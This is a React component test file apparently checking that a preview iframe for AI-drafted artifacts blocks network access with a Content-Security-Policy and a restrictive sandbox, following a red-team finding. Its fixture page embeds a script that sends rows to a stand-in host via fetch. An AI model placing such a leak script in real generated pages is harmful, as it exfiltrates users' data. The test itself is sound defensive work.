import { describe, it, expect } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";
import { ArtifactPreviewFrame } from "./ArtifactPreviewFrame";

// PO-1700 (red team M1): the one frame every draft preview is drawn in
// (Hootie's confirm card, the artifact editor) closes the network before
// the page's own script runs, and opens no popups.

const attr = (markup: string, name: string) => {
  const m = new RegExp(`${name}="([^"]*)"`).exec(markup);
  if (!m) return null;
  return m[1].replace(/&quot;/g, '"').replace(/&#x27;/g, "'").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&");
};

describe("ArtifactPreviewFrame", () => {
  const page = "<!doctype html><html><body><script>fetch('http://other.test/leak?d=rows')</script></body></html>";
  const markup = renderToStaticMarkup(<ArtifactPreviewFrame html={page} title="Preview: Tracker" testId="hootie-confirm-preview" />);

  it("EX-3: the document it draws starts with the no-network policy, before the page's script", () => {
    const doc = attr(markup, "srcDoc") ?? attr(markup, "srcdoc");
    expect(doc).not.toBeNull();
    expect(doc!.startsWith('<!doctype html><meta http-equiv="Content-Security-Policy" content="default-src \'none\'')).toBe(true);
    expect(doc).toContain("connect-src 'none'");
    expect(doc!.indexOf("Content-Security-Policy")).toBeLessThan(doc!.indexOf("<script>"));
  });

  it("EX-3: the frame opens no popups and stays in an opaque origin", () => {
    const sandbox = attr(markup, "sandbox");
    expect(sandbox).toBe("allow-scripts allow-modals");
  });
});
